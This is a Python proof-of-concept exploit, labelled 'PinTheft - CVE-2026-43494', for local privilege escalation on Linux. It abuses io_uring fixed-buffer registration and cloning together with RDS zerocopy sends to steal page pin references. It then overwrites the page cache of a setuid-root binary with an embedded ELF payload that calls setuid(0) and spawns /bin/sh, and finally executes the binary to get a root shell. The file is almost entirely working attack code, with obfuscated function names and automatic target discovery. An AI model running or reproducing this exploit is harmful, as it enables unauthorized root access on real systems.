#!/usr/bin/env python3
import argparse
import ctypes
import ctypes.util
import errno
import mmap
import os
import shutil
import signal
import socket
import stat
import struct
import sys
import tempfile
import time

PAGE_SIZE = 4096
PIN_BIAS = 1024
PORT_BASE = 20000
MAX_RETRIES = 5
DRAIN_PAGES = 256

AF_RDS = 21
SOCK_SEQPACKET = 5
SOL_RDS = 276
SO_RDS_TRANSPORT = 8
RDS_TRANS_TCP = 2
RDS_CMSG_ZCOPY_COOKIE = 12
SO_ZEROCOPY = 60
SO_SNDBUF = 7
MSG_ZEROCOPY = 0x4000000
MSG_DONTWAIT = 0x40

SYS_IO_URING_SETUP = 425
SYS_IO_URING_ENTER = 426
SYS_IO_URING_REGISTER = 427

IORING_OP_READ_FIXED = 4
IORING_REGISTER_BUFFERS = 0
IORING_REGISTER_CLONE_BUFFERS = 30
IORING_ENTER_GETEVENTS = 1
IORING_OFF_CQ_RING = 0x8000000
IORING_OFF_SQES = 0x10000000

PROT_READ = 1
PROT_WRITE = 2
PROT_NONE = 0
MAP_PRIVATE = 0x02
MAP_ANONYMOUS = 0x20
MAP_POPULATE = 0x8000
MAP_SHARED = 0x01

PARAMS_SQ_OFF = 40
PARAMS_CQ_OFF = 80
SQ_TAIL_OFF = 4
SQ_ARRAY_OFF = 24
CQ_HEAD_OFF = 0
CQ_TAIL_OFF = 4
CQ_MASK_OFF = 8
CQ_CQES_OFF = 20
SQE_SIZE = 64
CQE_SIZE = 16
CQE_RES_OFF = 8

SHELL_ELF = bytes((
    0x7f, 0x45, 0x4c, 0x46, 0x02, 0x01, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x03, 0x00, 0x3e, 0x00, 0x01, 0x00, 0x00, 0x00, 0x68, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x38, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x40, 0x00, 0x38, 0x00, 0x01, 0x00, 0x00, 0x00, 0x05, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00, 0x83, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x83, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x31, 0xff, 0xb0, 0x69, 0x0f, 0x05, 0x48, 0x8d,
    0x3d, 0xdb, 0xff, 0xff, 0xff, 0x6a, 0x00, 0x57, 0x48, 0x89, 0xe6, 0x31, 0xd2, 0x31, 0xc0, 0xb0,
    0x3b, 0x0f, 0x05,
))

SUID_DIRS = (
    "/usr/bin",
    "/bin",
    "/usr/sbin",
    "/sbin",
    "/usr/local/bin",
    "/usr/local/sbin",
)

libc = ctypes.CDLL(ctypes.util.find_library("c"), use_errno=True)
libc.syscall.restype = ctypes.c_long
libc.mprotect.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_int]
libc.mprotect.restype = ctypes.c_int
libc.munmap.argtypes = [ctypes.c_void_p, ctypes.c_size_t]
libc.munmap.restype = ctypes.c_int


def one(nr, *cargs):
    result = libc.syscall(ctypes.c_long(nr), *cargs)
    if result < 0:
        err = ctypes.get_errno()
        raise OSError(err, "%s: %s" % (nr, os.strerror(err)))
    return int(result)


def two(buf):
    return ctypes.addressof(ctypes.c_char.from_buffer(buf))


def three(cpu):
    os.sched_setaffinity(0, {cpu})


def four(explicit):
    if explicit:
        st = os.stat(explicit)
        if not (st.st_mode & stat.S_ISUID):
            raise RuntimeError("target is not setuid-root: %s" % explicit)
        return explicit

    found = []
    seen = set()
    for root in SUID_DIRS:
        try:
            with os.scandir(root) as entries:
                for entry in entries:
                    try:
                        st = entry.stat(follow_symlinks=False)
                    except OSError:
                        continue
                    if not (stat.S_ISREG(st.st_mode) and (st.st_mode & stat.S_ISUID)
                            and st.st_uid == 0 and os.access(entry.path, os.R_OK)):
                        continue
                    ident = (st.st_dev, st.st_ino)
                    if ident not in seen:
                        seen.add(ident)
                        found.append(entry.path)
        except OSError:
            continue

    found.sort()
    if not found:
        return None

    print("[*] suid-root binaries:", file=sys.stderr, flush=True)
    for i, path in enumerate(found, 1):
        print("  [%d] %s" % (i, path), file=sys.stderr, flush=True)
    sys.stderr.write("choose target: ")
    sys.stderr.flush()
    try:
        choice = int(sys.stdin.readline().strip())
    except (EOFError, ValueError):
        return None
    if choice < 1 or choice > len(found):
        print("[-] invalid choice", file=sys.stderr, flush=True)
        return None
    return found[choice - 1]


def five(target):
    name = os.path.basename(target)
    backup = "/tmp/.backup_%s_%d" % (name, os.getpid())
    shutil.copyfile(target, backup)
    print("[+] backup: %s" % backup, file=sys.stderr, flush=True)
    return backup


def six():
    fd, path = tempfile.mkstemp(prefix=".payload_", dir="/tmp")
    os.unlink(path)
    page = bytearray(PAGE_SIZE)
    page[:len(SHELL_ELF)] = SHELL_ELF
    os.write(fd, bytes(page))
    return fd


def seven(port, view, verbose):
    sock = socket.socket(AF_RDS, SOCK_SEQPACKET, 0)
    try:
        sock.setsockopt(socket.SOL_SOCKET, SO_ZEROCOPY, 1)
        sock.setsockopt(socket.SOL_SOCKET, SO_SNDBUF, 2 * PAGE_SIZE * 4)
        sock.setsockopt(SOL_RDS, SO_RDS_TRANSPORT, RDS_TRANS_TCP)
        sock.bind(("127.0.0.1", port))
        cookie = struct.pack("<I", 1)
        sock.sendmsg(
            [view],
            [(SOL_RDS, RDS_CMSG_ZCOPY_COOKIE, cookie)],
            MSG_ZEROCOPY | MSG_DONTWAIT,
            ("127.0.0.1", port + 1),
        )
    except OSError as err:
        if err.errno == errno.EFAULT:
            return True
        if verbose:
            print("    steal: %s" % err, file=sys.stderr, flush=True)
        return False
    finally:
        sock.close()
    return True


def eight(ring2_fd):
    pid = os.fork()
    if pid != 0:
        return pid
    os.set_inheritable(ring2_fd, True)
    for fd in range(0, 1024):
        if fd != ring2_fd:
            try:
                os.close(fd)
            except OSError:
                pass
    devnull = os.open("/dev/null", os.O_RDWR)
    os.dup2(devnull, 0)
    os.dup2(devnull, 1)
    os.dup2(devnull, 2)
    if devnull > 2:
        os.close(devnull)
    os.execv("/bin/sleep", ["/bin/sleep", "99999"])
    os._exit(1)


def nine(entries):
    params = ctypes.create_string_buffer(120)
    fd = one(
        SYS_IO_URING_SETUP,
        ctypes.c_uint(entries),
        ctypes.c_void_p(two(params)),
    )
    raw = params.raw
    sq_entries, cq_entries = struct.unpack_from("II", raw, 0)
    sq_tail_off = struct.unpack_from("I", raw, PARAMS_SQ_OFF + SQ_TAIL_OFF)[0]
    sq_array_off = struct.unpack_from("I", raw, PARAMS_SQ_OFF + SQ_ARRAY_OFF)[0]
    cq_head_off = struct.unpack_from("I", raw, PARAMS_CQ_OFF + CQ_HEAD_OFF)[0]
    cq_tail_off = struct.unpack_from("I", raw, PARAMS_CQ_OFF + CQ_TAIL_OFF)[0]
    cq_mask = struct.unpack_from("I", raw, PARAMS_CQ_OFF + CQ_MASK_OFF)[0]
    cq_cqes_off = struct.unpack_from("I", raw, PARAMS_CQ_OFF + CQ_CQES_OFF)[0]

    sq = mmap.mmap(fd, sq_array_off + sq_entries * 4, flags=MAP_SHARED)
    cq = mmap.mmap(
        fd,
        cq_cqes_off + cq_entries * CQE_SIZE,
        flags=MAP_SHARED,
        offset=IORING_OFF_CQ_RING,
    )
    sqes = mmap.mmap(
        fd,
        sq_entries * SQE_SIZE,
        flags=MAP_SHARED,
        offset=IORING_OFF_SQES,
    )
    sq_addr = two(sq)
    cq_addr = two(cq)
    return {
        "fd": fd,
        "sq": sq,
        "cq": cq,
        "sqes": sqes,
        "sq_tail": ctypes.c_uint32.from_address(sq_addr + sq_tail_off),
        "sq_array_off": sq_array_off,
        "cq_head": ctypes.c_uint32.from_address(cq_addr + cq_head_off),
        "cq_tail": ctypes.c_uint32.from_address(cq_addr + cq_tail_off),
        "cq_mask": cq_mask,
        "cq_cqes_off": cq_cqes_off,
    }


def ten(ring, addr, length):
    iov = struct.pack("<QQ", addr, length)
    return one(
        SYS_IO_URING_REGISTER,
        ctypes.c_int(ring["fd"]),
        ctypes.c_uint(IORING_REGISTER_BUFFERS),
        ctypes.c_char_p(iov),
        ctypes.c_uint(1),
    )


def eleven(ring, src_fd):
    arg = struct.pack("<8I", src_fd, 0, 0, 0, 0, 0, 0, 0)
    return one(
        SYS_IO_URING_REGISTER,
        ctypes.c_int(ring["fd"]),
        ctypes.c_uint(IORING_REGISTER_CLONE_BUFFERS),
        ctypes.c_char_p(arg),
        ctypes.c_uint(1),
    )


def twelve(ring, file_fd, addr, length):
    struct.pack_into(
        "<BBHiQQIIQH",
        ring["sqes"],
        0,
        IORING_OP_READ_FIXED,
        0,
        0,
        file_fd,
        0,
        addr,
        length,
        0,
        0x1234,
        0,
    )
    tail = ring["sq_tail"].value
    idx = tail & (len(ring["sqes"]) // SQE_SIZE - 1)
    struct.pack_into("<I", ring["sq"], ring["sq_array_off"] + idx * 4, idx)
    ring["sq_tail"].value = tail + 1
    return one(
        SYS_IO_URING_ENTER,
        ctypes.c_int(ring["fd"]),
        ctypes.c_uint(1),
        ctypes.c_uint(1),
        ctypes.c_uint(IORING_ENTER_GETEVENTS),
        ctypes.c_void_p(0),
        ctypes.c_size_t(0),
    )


def thirteen(ring):
    head = ring["cq_head"].value
    for _ in range(1000):
        if ring["cq_tail"].value != head:
            break
        time.sleep(0.001)
    if ring["cq_tail"].value == head:
        raise RuntimeError("CQ timeout")
    idx = head & ring["cq_mask"]
    off = ring["cq_cqes_off"] + idx * CQE_SIZE + CQE_RES_OFF
    res = struct.unpack_from("<i", ring["cq"], off)[0]
    ring["cq_head"].value = head + 1
    return res


def fourteen(ring):
    for key in ("sq", "cq", "sqes"):
        try:
            ring[key].close()
        except (BufferError, OSError):
            pass
    os.close(ring["fd"])


def fifteen(target, verbose):
    mm = mmap.mmap(
        -1,
        2 * PAGE_SIZE,
        prot=PROT_READ | PROT_WRITE,
        flags=MAP_PRIVATE | MAP_ANONYMOUS,
    )
    buf_addr = two(mm)
    mm[:PAGE_SIZE] = b"A" * PAGE_SIZE
    guard = ctypes.c_void_p(buf_addr + PAGE_SIZE)
    if libc.mprotect(guard, ctypes.c_size_t(PAGE_SIZE), ctypes.c_int(PROT_NONE)) != 0:
        raise OSError(ctypes.get_errno(), "mprotect guard failed")
    view = memoryview(mm)[:2 * PAGE_SIZE]

    ring = None
    ring2 = None
    daemon = 0
    drain = []
    try:
        ring = nine(4)
        ten(ring, buf_addr, PAGE_SIZE)
        print("[+] fixed buffer registered (+%d FOLL_PIN refs)" % PIN_BIAS,
              file=sys.stderr, flush=True)

        ring2 = nine(1)
        eleven(ring2, ring["fd"])
        daemon = eight(ring2["fd"])
        fourteen(ring2)
        ring2 = None
        if verbose:
            print("    daemon pid=%d holds cloned buffer" % daemon,
                  file=sys.stderr, flush=True)

        print("[*] stealing %d references..." % PIN_BIAS, file=sys.stderr, flush=True)
        stolen = 0
        errors = 0
        for i in range(PIN_BIAS):
            if seven(PORT_BASE + i * 2, view, verbose and errors < 3):
                stolen += 1
                if stolen % 256 == 0 and verbose:
                    print("    stolen %d/%d" % (stolen, PIN_BIAS),
                          file=sys.stderr, flush=True)
            else:
                errors += 1
        print("[+] stole %d/%d references" % (stolen, PIN_BIAS),
              file=sys.stderr, flush=True)
        if stolen < PIN_BIAS - 10:
            raise RuntimeError("too few stolen refs (rds/rds_tcp not available?)")

        fd = os.open(target, os.O_RDONLY)
        try:
            os.posix_fadvise(fd, 0, PAGE_SIZE, os.POSIX_FADV_DONTNEED)
        finally:
            os.close(fd)

        for _ in range(DRAIN_PAGES):
            drain.append(
                mmap.mmap(
                    -1,
                    PAGE_SIZE,
                    prot=PROT_READ | PROT_WRITE,
                    flags=MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE,
                )
            )

        if libc.munmap(ctypes.c_void_p(buf_addr), ctypes.c_size_t(PAGE_SIZE)) != 0:
            raise OSError(ctypes.get_errno(), "munmap failed")

        fd = os.open(target, os.O_RDONLY)
        try:
            os.pread(fd, PAGE_SIZE, 0)
        finally:
            os.close(fd)

        for page in drain:
            page.close()
        drain = []

        payload_fd = six()
        try:
            twelve(ring, payload_fd, buf_addr, PAGE_SIZE)
            res = thirteen(ring)
        finally:
            os.close(payload_fd)
        if res < 0:
            raise RuntimeError("READ_FIXED failed: %s" % os.strerror(-res))
        print("[+] READ_FIXED wrote %d bytes" % res, file=sys.stderr, flush=True)

        fd = os.open(target, os.O_RDONLY)
        try:
            check = os.pread(fd, len(SHELL_ELF), 0)
        finally:
            os.close(fd)
        if check != SHELL_ELF:
            raise RuntimeError("verification failed - page cache not overwritten")
        print("[+] page cache overwritten with %d-byte ELF" % len(SHELL_ELF),
              file=sys.stderr, flush=True)

        fourteen(ring)
        ring = None

        name = os.path.basename(target)
        print(
            "\n=== RESTORE: sudo cp /tmp/.backup_%s_%d %s && sudo chmod u+s %s ==="
            % (name, os.getpid(), target, target),
            file=sys.stderr,
            flush=True,
        )
        for fd in range(3, 1024):
            try:
                os.close(fd)
            except OSError:
                pass
        os.execv(target, [target])
    except Exception:
        if ring2 is not None:
            fourteen(ring2)
        if ring is not None:
            try:
                fourteen(ring)
            except Exception:
                pass
        for page in drain:
            page.close()
        if daemon:
            os.kill(daemon, signal.SIGKILL)
            os.waitpid(daemon, 0)
        raise


def main(argv=None):
    parser = argparse.ArgumentParser(
        prog="poc.py",
        description="PinTheft - CVE-2026-43494",
    )
    parser.add_argument("-t", "--target", help="setuid-root target binary")
    parser.add_argument("-v", "--verbose", action="store_true")
    args = parser.parse_args(argv)

    three(0)
    target = four(args.target)
    if not target:
        print("[-] no suid-root target found", file=sys.stderr)
        return 1
    print("[+] target: %s" % target, file=sys.stderr, flush=True)
    five(target)

    for attempt in range(MAX_RETRIES):
        print("[*] attempt %d/%d" % (attempt + 1, MAX_RETRIES),
              file=sys.stderr, flush=True)
        try:
            fifteen(target, args.verbose)
        except Exception as err:
            print("[-] %s" % err, file=sys.stderr, flush=True)
            time.sleep(1)
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
